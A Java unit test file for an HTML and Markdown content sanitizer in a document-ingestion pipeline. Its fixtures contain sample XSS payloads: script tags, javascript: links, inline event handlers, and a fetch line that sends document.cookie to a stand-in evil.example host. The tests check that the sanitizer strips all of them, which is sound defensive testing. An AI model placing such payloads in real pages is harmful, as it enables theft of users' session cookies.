package ro.iapc.rag.ingestdynamic;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assertions.assertTimeoutPreemptively;

import java.time.Duration;
import org.junit.jupiter.api.Test;

/** Story 2 Task 1 (boilerplate) and Task 4 (scripts and active content). */
class ContentSanitizerTest {

    private static final String PAGE = """
            <html><head><title>Password policy</title>
              <script>steal(document.cookie)</script><style>body{}</style>
              <meta http-equiv="refresh" content="0;url=https://evil.example">
            </head>
            <body>
              <header class="site-header"><a href="/">Home</a> Site name</header>
              <nav><a href="/a">Menu entry A</a><a href="/b">Menu entry B</a></nav>
              <div id="cookie-banner">We use cookies. <button>Accept all</button></div>
              <main>
                <h1>Password rules</h1>
                <p onclick="alert(1)">Passwords need <b>twelve</b> characters.</p>
                <iframe src="https://ads.example/frame"></iframe>
                <p>Rotate them <a href="javascript:alert(1)">every year</a>.</p>
                <div class="share-buttons">Share on social</div>
                <pre>keep
              this layout</pre>
                <object data="x.swf"></object><embed src="y.swf">
              </main>
              <aside class="sidebar">Related links</aside>
              <footer>Copyright 2026, all rights reserved</footer>
            </body></html>
            """;

    @Test
    void keepsTheArticleAndDropsPageChrome() {
        ContentSanitizer.Clean clean = ContentSanitizer.html(PAGE, "https://docs.example.org/policy");

        assertThat(clean.title()).isEqualTo("Password policy");
        assertThat(clean.text())
                .contains("Password rules", "Passwords need twelve characters.", "Rotate them every year.")
                .contains("keep\nthis layout")
                .doesNotContain("Menu entry", "cookies", "Accept all", "Copyright", "Related links", "Site name")
                .doesNotContain("Share on social");
    }

    @Test
    void stripsScriptsAndActiveContent() {
        String text =
                ContentSanitizer.html(PAGE, "https://docs.example.org/policy").text();

        assertThat(text)
                .doesNotContain("steal", "document.cookie", "alert", "javascript:", "onclick", "iframe", "swf")
                .doesNotContain("<", ">", "refresh");
    }

    @Test
    void usesTheBodyWhenThereIsNoMainOrArticle() {
        String text = ContentSanitizer.html(
                        "<body><nav>Menu</nav><p>Only paragraph.</p><footer>Foot</footer></body>", "")
                .text();
        assertThat(text).isEqualTo("Only paragraph.");
    }

    @Test
    void writesBlocksAsParagraphs() {
        String text = ContentSanitizer.html("<main><h2>Title</h2><p>One.</p><ul><li>a</li><li>b</li></ul></main>", "")
                .text();
        assertThat(text).isEqualTo("Title\n\nOne.\n\na\n\nb");
    }

    @Test
    void stripsActiveHtmlFromMarkdownAndKeepsTheText() {
        String markdown = """
                # Setup

                Run `List<String> names = load();` first.
                <script type="text/javascript">fetch('https://evil.example?c=' + document.cookie)</script>
                <img src="x.png" onerror="alert(1)" alt="diagram">
                See [the guide](javascript:alert(document.domain)) and <a href="JavaScript:void(0)">this</a>.
                <iframe src="https://ads.example"></iframe>
                """;

        String clean = ContentSanitizer.markdown(markdown);

        assertThat(clean)
                .contains("# Setup", "Run `List<String> names = load();` first.", "alt=\"diagram\"")
                .doesNotContain("evil.example", "document.cookie", "onerror", "alert", "<iframe")
                .doesNotContainIgnoringCase("javascript:");
    }

    @Test
    void handlesHostileMarkdownInLinearTime() {
        String hostile = "<script>" + "<".repeat(200_000) + "\n" + "<a " + " onx=1".repeat(50_000);
        assertTimeoutPreemptively(Duration.ofSeconds(2), () -> ContentSanitizer.markdown(hostile));
    }
}
